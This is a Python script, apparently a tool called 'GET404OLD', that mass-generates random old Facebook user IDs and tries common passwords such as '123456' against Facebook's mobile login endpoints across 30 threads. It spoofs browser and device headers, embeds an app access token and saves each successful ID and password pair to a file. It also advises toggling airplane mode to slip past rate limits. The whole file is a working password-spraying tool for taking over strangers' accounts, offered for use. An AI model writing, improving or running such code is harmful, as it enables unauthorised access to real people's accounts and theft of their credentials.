import os
import random
import re
import string
import sys
import time
import urllib
import uuid
from concurrent.futures import ThreadPoolExecutor as tred
from datetime import datetime
from random import randint as rr

import requests
from bs4 import BeautifulSoup
from requests.exceptions import ConnectionError

requests.urllib3.disable_warnings()

BRAND_NAME = "iam404ali"
TOOL_NAME = "GET404OLD"

# Global state
method = []
oks = []
cps = []
loop = 0
user = []

# Terminal colors
X = "\x1b[1;37m"
rad = "\x1b[38;5;196m"
G = "\x1b[38;5;46m"
Y = "\x1b[38;5;220m"
PP = "\x1b[38;5;203m"
RR = "\x1b[38;5;196m"
GS = "\x1b[38;5;40m"
W = "\x1b[1;37m"


def clear():
    os.system("cls" if "win" in sys.platform else "clear")


def linex():
    print("\x1b[38;5;48m━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━")


def windows():
    aV = str(random.choice(range(10, 20)))
    A = (
        f"Mozilla/5.0 (Windows; U; Windows NT {random.choice(range(5, 7))}.1; en-US) "
        f"AppleWebKit/534.{aV} (KHTML, like Gecko) "
        f"Chrome/{random.choice(range(8, 12))}.0.{random.choice(range(552, 661))}.0 Safari/534.{aV}"
    )
    bV = str(random.choice(range(1, 36)))
    bx = str(random.choice(range(34, 38)))
    bz = f"5{bx}.{bV}"
    B = (
        f"Mozilla/5.0 (Windows NT {random.choice(range(5, 7))}.{random.choice(['2', '1'])}) "
        f"AppleWebKit/{bz} (KHTML, like Gecko) "
        f"Chrome/{random.choice(range(12, 42))}.0.{random.choice(range(742, 2200))}.{random.choice(range(1, 120))} Safari/{bz}"
    )
    cV = str(random.choice(range(1, 36)))
    cx = str(random.choice(range(34, 38)))
    cz = f"5{cx}.{cV}"
    C = (
        f"Mozilla/5.0 (Windows NT 6.{random.choice(['2', '1'])}; WOW64) "
        f"AppleWebKit/{cz} (KHTML, like Gecko) "
        f"Chrome/{random.choice(range(12, 42))}.0.{random.choice(range(742, 2200))}.{random.choice(range(1, 120))} Safari/{cz}"
    )
    D = (
        f"Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
        f"(KHTML, like Gecko) Chrome/121.0.{random.choice(range(1, 7120))}.0 Safari/537.36"
    )
    return random.choice([A, B, C, D])


def window1():
    aV = str(random.choice(range(10, 20)))
    A = (
        f"Mozilla/5.0 (Windows; U; Windows NT {random.choice(range(6, 11))}.0; en-US) "
        f"AppleWebKit/534.{aV} (KHTML, like Gecko) "
        f"Chrome/{random.choice(range(80, 122))}.0.{random.choice(range(4000, 7000))}.0 Safari/534.{aV}"
    )
    bV = str(random.choice(range(1, 36)))
    bx = str(random.choice(range(34, 38)))
    bz = f"5{bx}.{bV}"
    B = (
        f"Mozilla/5.0 (Windows NT {random.choice(range(6, 11))}.{random.choice(['0', '1'])}) "
        f"AppleWebKit/{bz} (KHTML, like Gecko) "
        f"Chrome/{random.choice(range(80, 122))}.0.{random.choice(range(4000, 7000))}.{random.choice(range(50, 200))} Safari/{bz}"
    )
    cV = str(random.choice(range(1, 36)))
    cx = str(random.choice(range(34, 38)))
    cz = f"5{cx}.{cV}"
    C = (
        f"Mozilla/5.0 (Windows NT 6.{random.choice(['0', '1', '2'])}; WOW64) "
        f"AppleWebKit/{cz} (KHTML, like Gecko) "
        f"Chrome/{random.choice(range(80, 122))}.0.{random.choice(range(4000, 7000))}.{random.choice(range(50, 200))} Safari/{cz}"
    )
    latest_build = rr(6000, 9000)
    latest_patch = rr(100, 200)
    D = (
        f"Mozilla/5.0 (Windows NT {random.choice(['10.0', '11.0'])}; Win64; x64) "
        f"AppleWebKit/537.36 (KHTML, like Gecko) Chrome/139.0.{latest_build}.{latest_patch} Safari/537.36"
    )
    return random.choice([A, B, C, D])


sys.stdout.write(f"\x1b]2;𓆩【{TOOL_NAME} | {BRAND_NAME}】𓆪 \x07")


def ____banner____():
    clear()
    print(
        f"""\033[1;32m

                  (\\  (\\
 („• ֊ •„)   Assalamualaikum. . . 💌
 ━O━O━━━━━━━━━━━━━━━━━━━━━━━
[{TOOL_NAME}]'s Tool! 🐇 💨
┊🌺 Tool  : {TOOL_NAME}
┊🌼 Brand : {BRAND_NAME}
┊🌻 Mode  : Direct Access
============================
           {TOOL_NAME} BY {BRAND_NAME}
\033[0m"""
    )


def creationyear(uid):
    uid = str(uid)
    if len(uid) == 15:
        if uid.startswith(("1000000000", "100000000", "10000000")):
            return "2009"
        if uid.startswith(("1000000", "1000001", "1000002", "1000003", "1000004", "1000005")):
            return "2009"
        if uid.startswith(("1000006", "1000007", "1000008", "1000009", "100001")):
            return "2010"
        if uid.startswith(("100002", "100003")):
            return "2011"
        if uid.startswith("100004"):
            return "2012"
        if uid.startswith(("100005", "100006")):
            return "2013"
        if uid.startswith(("100007", "100008")):
            return "2014"
        if uid.startswith("100009"):
            return "2015"
        if uid.startswith("10001"):
            return "2016"
        if uid.startswith("10002"):
            return "2017"
        if uid.startswith("10003"):
            return "2018"
        if uid.startswith("10004"):
            return "2019"
        if uid.startswith("10005"):
            return "2020"
        if uid.startswith("10006"):
            return "2021"
        if uid.startswith(("10007", "10008")):
            return "2022"
        if uid.startswith("10009"):
            return "2023"
        return ""
    if len(uid) in (9, 10):
        return "2008"
    if len(uid) == 8:
        return "2007"
    if len(uid) == 7:
        return "2006"
    if len(uid) == 14 and uid.startswith("61"):
        return "2024"
    return ""


def prompt_limit():
    ____banner____()
    print(f"       {rad}({W}★{rad}){W}>{rad}×{W}<{G}EXAMPLE {Y}:{G} 20000 / 30000 / 99999")
    while True:
        raw = input(f"       {rad}({W}★{rad}){W}>{rad}×{W}<{G}SELECT {Y}:{G} ").strip()
        if raw.isdigit() and int(raw) > 0:
            return int(raw)
        print(f"    {rad}[!] Please enter a valid positive number.")


def prompt_method():
    print(f"       {rad}({W}A{rad}){W}>{rad}×{W}<{G}METHOD 1")
    print(f"       {rad}({W}B{rad}){W}>{rad}×{W}<{G}METHOD 2")
    linex()
    return input(f"       {rad}({W}★{rad}){W}>{rad}×{W}<{G}CHOICE {W}(A/B): {Y}").strip().upper()


def run_pool(uids, meth, limit, note):
    if meth not in ("A", "B"):
        print(f"    {rad}[!] INVALID METHOD SELECTED")
        time.sleep(1.5)
        return

    with tred(max_workers=30) as pool:
        ____banner____()
        print(f"       {rad}({W}★{rad}){W}>{rad}×{W}<{G}TOTAL ID FROM CRACK {Y}: {G} {limit}{W}")
        print(f"       {rad}({W}★{rad}){W}>{rad}×{W}<{G}{note}{G}")
        linex()
        target_fn = login_1 if meth == "A" else login_2
        for uid in uids:
            pool.submit(target_fn, uid)


def BNG_71_():
    ____banner____()
    print(f"       {rad}({W}A{rad}){W}>{rad}×{W}<{G}{TOOL_NAME} OLD ACCOUNT TOOL")
    linex()
    choice = input(f"       {rad}({W}★{rad}){W}>{rad}×{W}<{G}CHOICE  {W}: {Y}").strip()
    if choice in ("A", "a", "01", "1"):
        old_clone()
    else:
        print(f"\n    {rad}Choose Valid Option... ")
        time.sleep(2)
        BNG_71_()


def old_clone():
    ____banner____()
    print(f"       {rad}({W}A{rad}){W}>{rad}×{W}<\x1b[38;5;49mALL SERIES")
    linex()
    print(f"       {rad}({W}B{rad}){W}>{rad}×{W}<\x1b[38;5;49m100003/4 SERIES")
    linex()
    print(f"       {rad}({W}C{rad}){W}>{rad}×{W}<\x1b[38;5;49m2009 series")
    linex()
    choice = input(f"       {rad}({W}★{rad}){W}>{rad}×{W}<\x1b[38;5;41mCHOICE  {W}: {Y}").strip()
    if choice in ("A", "a", "01", "1"):
        old_One()
    elif choice in ("B", "b", "02", "2"):
        old_Tow()
    elif choice in ("C", "c", "03", "3"):
        old_Tree()
    else:
        print(f"\n[×]{rad} Choose Value Option... ")
        time.sleep(1.5)
        old_clone()


def old_One():
    uids = []
    ____banner____()
    print(f"       {rad}({W}★{rad}){W}>{rad}×{W}<\x1b[38;5;49mOld Code {Y}:{G} 2010-2014")
    ask = input(f"       {rad}({W}★{rad}){W}>{rad}×{W}<\x1b[38;5;41mSELECT {Y}:{G} ").strip()
    linex()
    limit = prompt_limit()
    linex()

    star = "10000"
    upper = 1999999999 if ask == "1" else 4999999999
    for _ in range(limit):
        data = str(random.choice(range(1000000000, upper)))
        uids.append(star + data)

    meth = prompt_method()
    run_pool(uids, meth, limit, "USE AIRPLANE MOD FOR GOOD RESULT")


def old_Tow():
    uids = []
    ____banner____()
    print(f"       {rad}({W}★{rad}){W}>{rad}×{W}<{G}OLD CODE {Y}:{G} 2010-2014")
    _ = input(f"       {rad}({W}★{rad}){W}>{rad}×{W}<{G}SELECT {Y}:{G} ")
    linex()
    limit = prompt_limit()
    linex()

    prefixes = ["100003", "100004"]
    for _ in range(limit):
        prefix = random.choice(prefixes)
        suffix = "".join(random.choices("0123456789", k=9))
        uids.append(prefix + suffix)

    meth = prompt_method()
    run_pool(uids, meth, limit, "USE AIRPLANE MOD FOR GOOD RESULT")


def old_Tree():
    uids = []
    ____banner____()
    print(f"       {rad}({W}★{rad}){W}>{rad}×{W}<{G}OLD CODE {Y}:{G} 2009-2010")
    _ = input(f"       {rad}({W}★{rad}){W}>{rad}×{W}<{G}SELECT {Y}:{G} ")
    linex()
    limit = prompt_limit()
    linex()

    prefix = "1000004"
    for _ in range(limit):
        suffix = "".join(random.choices("0123456789", k=8))
        uids.append(prefix + suffix)

    meth = prompt_method()
    run_pool(uids, meth, limit, "HAR 5 MINT ME AEROPLANE MODE LGAO")


def save_ok(path, uid, pw):
    try:
        with open(path, "a", encoding="utf-8") as f:
            f.write(f"{uid}|{pw}\n")
    except OSError:
        with open(os.path.basename(path), "a", encoding="utf-8") as f:
            f.write(f"{uid}|{pw}\n")


def login_1(uid):
    global loop
    try:
        sys.stdout.write(
            f"\r\r{W}{rad}+{W}{rad}({W}{TOOL_NAME} OK ID-M1{rad}){W}{rad}{W}{rad}(\x1b[38;5;192m{loop}{rad}){W}{rad}{W}{rad}({W}OK{rad}){W}{rad}{W}{rad}(\x1b[38;5;192m{len(oks)}{rad})"
        )
        sys.stdout.flush()

        with requests.Session() as session:
            for pw in ("123456", "1234567", "12345678", "123456789"):
                data = {
                    "adid": str(uuid.uuid4()),
                    "format": "json",
                    "device_id": str(uuid.uuid4()),
                    "cpl": "true",
                    "family_device_id": str(uuid.uuid4()),
                    "credentials_type": "device_based_login_password",
                    "error_detail_type": "button_with_disabled",
                    "source": "device_based_login",
                    "email": str(uid),
                    "password": str(pw),
                    "access_token": "350685531728|62f8ce9f74b12f84c123cc23437a4a32",
                    "generate_session_cookies": "1",
                    "meta_inf_fbmeta": "",
                    "advertiser_id": str(uuid.uuid4()),
                    "currently_logged_in_userid": "0",
                    "locale": "en_US",
                    "client_country_code": "US",
                    "method": "auth.login",
                    "fb_api_req_friendly_name": "authenticate",
                    "fb_api_caller_class": "com.facebook.account.login.protocol.Fb4aAuthHandler",
                    "api_key": "882a8490361da98702bf97a021ddc14d",
                }
                headers = {
                    "User-Agent": window1(),
                    "Content-Type": "application/x-www-form-urlencoded",
                    "Host": "graph.facebook.com",
                    "X-FB-Net-HNI": "25227",
                    "X-FB-SIM-HNI": "29752",
                    "X-FB-Connection-Type": "MOBILE.LTE",
                    "X-Tigon-Is-Retry": "False",
                    "x-fb-session-id": "nid=jiZ+yNNBgbwC;pid=Main;tid=132;",
                    "x-fb-device-group": "5120",
                    "X-FB-Friendly-Name": "ViewerReactionsMutation",
                    "X-FB-Request-Analytics-Tags": "graphservice",
                    "X-FB-HTTP-Engine": "Liger",
                    "X-FB-Client-IP": "True",
                    "X-FB-Server-Cluster": "True",
                    "x-fb-connection-token": "d29d67d37eca387482a8a5b740f84f62",
                }
                resp = session.post(
                    "https://b-graph.facebook.com/auth/login",
                    data=data,
                    headers=headers,
                    allow_redirects=False,
                    timeout=15,
                )
                res = resp.json()
                if "session_key" in res:
                    print(
                        f"\r\r{W}>{rad}├Ч{W}<{rad}({W}{TOOL_NAME}{rad}) \x1b[1;97m= {G}{uid} \x1b[1;97m= {G}{pw} \x1b[1;97m= \x1b[38;5;45m{creationyear(uid)}"
                    )
                    save_ok(f"/sdcard/{TOOL_NAME}-OLD-M1-OK.txt", uid, pw)
                    oks.append(uid)
                    break
                if "www.facebook.com" in res.get("error", {}).get("message", ""):
                    print(
                        f"\r\r{W}{rad}{W}{rad}({W}{TOOL_NAME}{rad}) \x1b[1;97m= {G}{uid} \x1b[1;97m= {G}{pw} \x1b[1;97m= \x1b[38;5;45m{creationyear(uid)}"
                    )
                    save_ok(f"/sdcard/{TOOL_NAME}-OLD-M1-OK.txt", uid, pw)
                    oks.append(uid)
                    break
        loop += 1
    except Exception:
        loop += 1
        time.sleep(2)


def login_2(uid):
    global loop
    try:
        sys.stdout.write(
            f"\r\r{W}{rad}+{W}{rad}({W}{TOOL_NAME}-M2{rad}){W}{rad}{W}{rad}(\x1b[38;5;192m{loop}{rad}){W}{rad}{W}{rad}({W}OK{rad}){W}{rad}{W}{rad}(\x1b[38;5;192m{len(oks)}{rad})"
        )
        sys.stdout.flush()

        with requests.Session() as session:
            for pw in ("123456", "123123", "1234567", "12345678", "123456789"):
                headers = {
                    "x-fb-connection-bandwidth": str(rr(20000000, 29999999)),
                    "x-fb-sim-hni": str(rr(20000, 40000)),
                    "x-fb-net-hni": str(rr(20000, 40000)),
                    "x-fb-connection-quality": "EXCELLENT",
                    "x-fb-connection-type": "cell.CTRadioAccessTechnologyHSDPA",
                    "user-agent": window1(),
                    "content-type": "application/x-www-form-urlencoded",
                    "x-fb-http-engine": "Liger",
                }
                params = {
                    "format": "json",
                    "email": str(uid),
                    "password": str(pw),
                    "credentials_type": "device_based_login_password",
                    "generate_session_cookies": "1",
                    "error_detail_type": "button_with_disabled",
                    "source": "device_based_login",
                    "meta_inf_fbmeta": " ",
                    "currently_logged_in_userid": "0",
                    "method": "GET",
                    "locale": "en_US",
                    "client_country_code": "US",
                    "fb_api_caller_class": "com.facebook.fos.headersv2.fb4aorca.HeadersV2ConfigFetchRequestHandler",
                    "access_token": "350685531728|62f8ce9f74b12f84c123cc23437a4a32",
                    "fb_api_req_friendly_name": "authenticate",
                    "cpl": "true",
                }
                resp = session.get(
                    "https://b-api.facebook.com/method/auth.login",
                    params=params,
                    headers=headers,
                    timeout=15,
                )
                po = resp.json()
                if "session_key" in po or "session_key" in str(po):
                    print(
                        f"\r\r{W}{rad}{W}<{rad}({W}{TOOL_NAME} XD{rad}) \x1b[1;97m= {G}{uid} \x1b[1;97m= {G}{pw} \x1b[1;97m= \x1b[38;5;45m{creationyear(uid)}"
                    )
                    save_ok(f"/sdcard/{TOOL_NAME}-OLD-M2-OK.txt", uid, pw)
                    oks.append(uid)
                    break
        loop += 1
    except Exception:
        loop += 1


if __name__ == "__main__":
    BNG_71_()
